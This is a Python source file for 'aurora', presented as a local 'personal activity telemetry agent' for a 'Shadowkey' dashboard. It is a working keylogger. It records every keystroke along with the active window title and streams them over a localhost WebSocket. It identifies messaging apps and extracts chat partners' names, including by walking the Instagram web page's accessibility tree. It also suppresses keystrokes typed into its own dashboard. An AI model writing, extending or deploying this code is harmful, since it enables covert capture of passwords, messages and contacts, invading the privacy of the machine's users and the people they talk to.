"""
aurora — personal activity telemetry agent
----------------------------------------------------------
Captures keystrokes + active-window info from the LOCAL machine
and streams them to the Shadowkey dashboard over a local-only
WebSocket on 127.0.0.1:8765.

Runs only on this PC. Nothing is sent anywhere else.
Stop with Ctrl+C in this terminal.
"""

import asyncio
import json
import os
import re
import threading
import time
from collections import Counter
from datetime import datetime

from pynput import keyboard

import websockets

try:
    import pygetwindow as gw
except Exception:
    gw = None

try:
    import uiautomation as uia
    _UIA_OK = True
except Exception:
    uia = None
    _UIA_OK = False


# --- social-media "who am I chatting with" extraction ----------------
BROWSER_SUFFIXES = [
    " - Google Chrome", " — Google Chrome",
    " - Mozilla Firefox", " — Mozilla Firefox",
    " - Microsoft\u200b Edge", " - Microsoft Edge", " — Microsoft Edge",
    " - Brave", " — Brave",
    " - Opera", " — Opera",
    " - Vivaldi", " — Vivaldi",
]

# keyword → label mapping; any window title containing one of the keys is
# flagged as that app. First match wins.
SOCIAL_APPS = [
    ("instagram",       "Instagram"),
    ("whatsapp",        "WhatsApp"),
    ("messenger",       "Messenger"),
    ("facebook",        "Facebook"),
    ("telegram",        "Telegram"),
    ("discord",         "Discord"),
    ("snapchat",        "Snapchat"),
    ("tiktok",          "TikTok"),
    ("twitter",         "Twitter"),
    (" / x",            "X"),     # match literal " / X" seen in X titles
    ("- x ",            "X"),
    ("signal",          "Signal"),
    ("slack",           "Slack"),
    ("reddit",          "Reddit"),
]

# precise "person name" patterns (first capture group = person)
SOCIAL_PATTERNS = [
    re.compile(r"^(.+?)\s*[•·|]\s*(?:Chats|Direct|Messages|DMs)\s*[•·|]\s*Instagram", re.I),
    re.compile(r"^(.+?)\s*\(@[^)]+\)\s*[•·|]\s*Instagram", re.I),
    re.compile(r"^Chat\s+with\s+(.+?)\s*[•·|\-–—]", re.I),
    re.compile(r"^(.+?)\s*[-–—]\s*WhatsApp", re.I),
    re.compile(r"^(.+?)\s*[-–—]\s*Messenger", re.I),
    re.compile(r"^(.+?)\s*[-–—]\s*Telegram", re.I),
    re.compile(r"^(?:@)?(.+?)\s*[-–—|]\s*Discord", re.I),
    re.compile(r"^(.+?)\s*[-–—|]\s*Snapchat", re.I),
    re.compile(r"^Messages?\s+with\s+(.+?)\s*[/|]\s*(?:X|Twitter)", re.I),
]

# generic landing words we should NOT treat as a person name
SOCIAL_LANDING = {
    "direct", "chats", "messages", "message", "inbox", "dm", "dms", "home",
    "instagram", "whatsapp", "messenger", "telegram", "discord", "snapchat",
    "x", "twitter", "facebook", "tiktok", "signal", "slack", "reddit",
    "notifications",
}


def _strip_browser(title):
    t = title.strip()
    lowered = t.lower()
    for suf in BROWSER_SUFFIXES:
        if lowered.endswith(suf.lower()):
            return t[: -len(suf)].rstrip()
    return t


def _detect_app(title_lower):
    for needle, label in SOCIAL_APPS:
        if needle in title_lower:
            return label
    return None


def _clean_name(s):
    s = re.sub(r"^\(\d+\)\s*", "", s)      # drop "(3) " unread counters
    s = s.strip(" -•·|—–")
    return s


def extract_chat(title):
    """Return {'app': 'Instagram', 'chat': 'Name'|None, 'raw': '...'} for any social-media window.
       Returns None only when the window isn't a social-media app at all."""
    if not title:
        return None
    t = _strip_browser(title)
    low = t.lower()
    app = _detect_app(low)
    if not app:
        return None

    # try exact patterns first
    for rx in SOCIAL_PATTERNS:
        m = rx.match(t)
        if m:
            name = _clean_name(m.group(1))
            if name and name.lower() not in SOCIAL_LANDING and len(name) <= 60:
                return {"app": app, "chat": name, "raw": t}

    # fallback: take whatever text appears BEFORE the app keyword
    idx = low.find(app.lower())
    if idx > 0:
        prefix = _clean_name(t[:idx])
        if prefix and prefix.lower() not in SOCIAL_LANDING and len(prefix) <= 60:
            return {"app": app, "chat": prefix, "raw": t}

    # Deep sniffer fallback: UI Automation may have read the chat name from
    # the browser's DOM (this is how we get Instagram names since the tab
    # title never contains them).
    with _deep_cache_lock:
        deep_app  = _deep_cache.get("app")
        deep_name = _deep_cache.get("name")
    if deep_app and deep_name and deep_app.lower() == app.lower():
        return {"app": app, "chat": deep_name, "raw": t}

    # nothing parseable, but we know which app
    return {"app": app, "chat": None, "raw": t}


HOST = "127.0.0.1"
PORT = 8765

# the only non-printable key we show is space
SPECIAL = {
    "space": " ",
}
# keys we silently drop (modifiers, nav, control keys — no backspace/tab/enter/etc. shown)
SKIP = {
    "shift", "shift_r", "shift_l",
    "ctrl", "ctrl_l", "ctrl_r",
    "alt", "alt_l", "alt_r", "alt_gr",
    "cmd", "cmd_l", "cmd_r",
    "caps_lock", "num_lock", "scroll_lock",
    "backspace", "delete", "insert",
    "tab", "enter", "esc",
    "up", "down", "left", "right",
    "home", "end", "page_up", "page_down",
    "f1", "f2", "f3", "f4", "f5", "f6",
    "f7", "f8", "f9", "f10", "f11", "f12",
    "print_screen", "pause", "menu",
}

clients = set()
send_queue: "asyncio.Queue" = None   # created in main()
main_loop: "asyncio.AbstractEventLoop" = None

# rolling buffer of recent tokens (one "line" of typing)
buf = []
buf_window = "—"
buf_last = time.time()
buf_lock = threading.Lock()

FLUSH_IDLE_MS = 900    # flush after idle pause
FLUSH_MAX = 50         # flush after N tokens
FLUSH_TICK = 0.25      # how often the flusher checks


def active_window():
    if gw is None:
        return "unknown"
    try:
        w = gw.getActiveWindow()
        if w and w.title:
            return w.title[:80]
    except Exception:
        pass
    return "unknown"


def tokenize(key):
    """Turn a pynput key event into a short display token, or None to skip."""
    try:
        ch = key.char
        if ch is not None:
            return ch
    except AttributeError:
        pass
    name = str(key).replace("Key.", "")
    if name in SKIP:
        return None
    if name in SPECIAL:
        return SPECIAL[name]
    return "[" + name + "]"


def flush_locked():
    """Caller must hold buf_lock. Pushes the current line to the send queue."""
    global buf, buf_window
    if not buf:
        return
    payload = {
        "type":   "keys",
        "ts":     datetime.now().strftime("%H:%M:%S"),
        "window": buf_window or "—",
        "keys":   list(buf),
        "len":    sum(1 for t in buf if len(t) == 1 and not t.isspace()) + buf.count(" "),
    }
    buf = []
    buf_window = "—"
    if main_loop and send_queue is not None:
        main_loop.call_soon_threadsafe(send_queue.put_nowait, payload)


# --- Deep chat-partner sniffer (reads browser DOM via Windows UI Automation) ---
# Needed because Instagram web's tab title is always just "Instagram" and
# never includes the chat partner's name. We poll the foreground window on a
# background thread and walk its accessibility tree.
_deep_cache_lock = threading.Lock()
_deep_cache = {"app": None, "name": None}

_NAME_BLACKLIST = {
    "messages", "message", "new message", "messenger", "instagram", "home",
    "chats", "direct", "inbox", "notifications", "profile", "explore",
    "reels", "your activity", "video chat", "call", "more options",
    "message requests", "settings", "search", "back", "send", "send message",
    "write a message", "type a message", "new chat", "story", "stories",
    "following", "followers", "saved", "activity", "liked", "create",
    "live", "marketplace", "groups", "friends", "see all", "show more",
    "options", "you", "whatsapp web", "telegram web", "messenger web",
    "active now", "typing", "typing...", "last active", "recently active",
    "online", "offline", "away", "do not disturb", "seen", "delivered",
    "reply", "react", "unsend", "mute", "unmute", "block", "unblock",
    "voice call", "start video call", "start voice call", "view profile",
    "view profile info", "conversation information", "info",
    "ai studio", "meta ai", "new", "requests", "edit", "edit profile",
    "loading", "sent", "sending", "leave", "leave chat",
}


def _looks_like_name(s):
    if not s:
        return False
    s = s.strip()
    if len(s) < 2 or len(s) > 50:
        return False
    low = s.lower()
    if low in _NAME_BLACKLIST:
        return False
    # must contain at least one letter and be mostly printable
    if not any(c.isalpha() for c in s):
        return False
    # skip stuff that looks like a URL / status line
    if "http" in low or "://" in low:
        return False
    return True


AURORA_DEBUG = os.environ.get("AURORA_DEBUG", "").strip() == "1"
_DEBUG_LOG_PATH = os.path.join(os.path.dirname(os.path.abspath(__file__)), "aurora_debug.log")


def _dlog(msg):
    if not AURORA_DEBUG:
        return
    try:
        with open(_DEBUG_LOG_PATH, "a", encoding="utf-8") as f:
            f.write("[{}] {}\n".format(datetime.now().strftime("%H:%M:%S"), msg))
    except Exception:
        pass


def _collect_candidates(ctrl, out, depth=0, max_depth=16, budget=None):
    """Walk accessibility tree, collect (typename, name, depth) of plausible name elements."""
    if budget is None:
        budget = [600]
    if depth > max_depth or budget[0] <= 0:
        return
    try:
        children = ctrl.GetChildren()
    except Exception:
        return
    for child in children:
        budget[0] -= 1
        if budget[0] <= 0:
            return
        try:
            tn = child.ControlTypeName or ""
            nm = (child.Name or "").strip()
            if tn in ("HeadingControl", "HeaderControl",
                      "HyperlinkControl", "TextControl"):
                if _looks_like_name(nm):
                    out.append((tn, nm, depth))
        except Exception:
            pass
        _collect_candidates(child, out, depth + 1, max_depth, budget)


def _best_instagram_name(candidates):
    """Pick the most likely chat-partner name. Priority:
       1. HeadingControl nearest the top of the DOM (= open thread header on IG web)
       2. HyperlinkControl that appears exactly once (sidebar names repeat)
       3. Any plausible candidate, shallowest first."""
    if not candidates:
        return None
    headings = [c for c in candidates if c[0] in ("HeadingControl", "HeaderControl")]
    if headings:
        headings.sort(key=lambda c: c[2])
        return headings[0][1]
    link_counts = Counter(c[1] for c in candidates if c[0] == "HyperlinkControl")
    unique_links = [c for c in candidates
                    if c[0] == "HyperlinkControl" and link_counts[c[1]] == 1]
    if unique_links:
        unique_links.sort(key=lambda c: c[2])
        return unique_links[0][1]
    candidates_sorted = sorted(candidates, key=lambda c: c[2])
    return candidates_sorted[0][1]


def _sniff_chat_partner():
    """Runs in a background thread. Polls foreground window and caches chat partner name."""
    if not _UIA_OK:
        return
    try:
        uia.InitializeUIAutomationInCurrentThread()
    except Exception:
        pass
    while True:
        try:
            win = uia.GetForegroundControl()
            title = (win.Name or "") if win else ""
            is_instagram = "instagram" in title.lower()
            if is_instagram:
                doc = None
                try:
                    doc = win.DocumentControl(searchDepth=15)
                    if not doc.Exists(0.5, 0):
                        doc = None
                except Exception:
                    doc = None
                root = doc or win
                candidates = []
                _collect_candidates(root, candidates)
                name = _best_instagram_name(candidates)
                _dlog("title={!r} candidates_head={} picked={!r}".format(
                    title, candidates[:10], name))
                with _deep_cache_lock:
                    _deep_cache["app"]  = "Instagram"
                    _deep_cache["name"] = name
            else:
                with _deep_cache_lock:
                    if _deep_cache.get("app") == "Instagram":
                        _deep_cache["app"]  = None
                        _deep_cache["name"] = None
        except Exception as e:
            _dlog("sniff exception: {!r}".format(e))
        time.sleep(1.2)


DASHBOARD_MARKERS = ("shadowkey", "control center", "authenticate")

def is_own_dashboard(title):
    if not title:
        return False
    low = title.lower()
    return any(m in low for m in DASHBOARD_MARKERS)


def on_press(key):
    """Stream every keystroke instantly. Only skip modifier / navigation keys.
       Enter still fires a 'flush' event so the dashboard can start a new line.
       Keystrokes typed INTO the ShadowKey dashboard itself are suppressed."""
    raw = str(key).replace("Key.", "")
    is_enter = raw == "enter"

    tok = tokenize(key)
    ts  = datetime.now().strftime("%H:%M:%S")
    win = active_window()

    # ignore anything we type into the dashboard/login page itself
    if is_own_dashboard(win):
        return

    chat = extract_chat(win)

    if tok is not None:
        payload = {"type": "key", "ch": tok, "ts": ts, "window": win, "chat": chat}
        if main_loop and send_queue is not None:
            main_loop.call_soon_threadsafe(send_queue.put_nowait, payload)

    if is_enter:
        payload = {"type": "flush", "ts": ts, "window": win, "chat": chat}
        if main_loop and send_queue is not None:
            main_loop.call_soon_threadsafe(send_queue.put_nowait, payload)


async def flusher():
    """No-op: we stream per-keystroke now, dashboard handles line rollover."""
    while True:
        await asyncio.sleep(60)


async def broadcaster():
    """Drains queue, sends to all connected websocket clients."""
    while True:
        payload = await send_queue.get()
        msg = json.dumps(payload)
        if not clients:
            continue
        stale = []
        for ws in list(clients):
            try:
                await ws.send(msg)
            except Exception:
                stale.append(ws)
        for s in stale:
            clients.discard(s)


async def stats_ticker():
    """Sends a lightweight status packet every 2s (active window + chat + counts)."""
    while True:
        await asyncio.sleep(2)
        win = active_window()
        payload = {
            "type":   "stats",
            "ts":     datetime.now().strftime("%H:%M:%S"),
            "window": win,
            "chat":   extract_chat(win),
            "clients": len(clients),
        }
        if main_loop and send_queue is not None:
            send_queue.put_nowait(payload)


async def handler(ws):
    clients.add(ws)
    try:
        await ws.send(json.dumps({
            "type": "hello",
            "msg":  "aurora online",
            "host": HOST,
            "port": PORT,
        }))
        async for _msg in ws:
            # dashboard may send pings or commands in future; ignore for now
            pass
    except Exception:
        pass
    finally:
        clients.discard(ws)


async def main():
    global send_queue, main_loop
    main_loop = asyncio.get_running_loop()
    send_queue = asyncio.Queue()

    listener = keyboard.Listener(on_press=on_press)
    listener.daemon = True
    listener.start()

    if _UIA_OK:
        sniffer = threading.Thread(target=_sniff_chat_partner, daemon=True)
        sniffer.start()

    print("=" * 54)
    print("  aurora  \u2022  personal activity telemetry agent")
    print("=" * 54)
    print("  bound   : ws://{}:{}".format(HOST, PORT))
    print("  scope   : this PC only (localhost)")
    print("  stop    : press Ctrl+C")
    print("-" * 54)

    async with websockets.serve(handler, HOST, PORT):
        await asyncio.gather(broadcaster(), flusher(), stats_ticker())


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print("\n\u2715 aurora stopped")
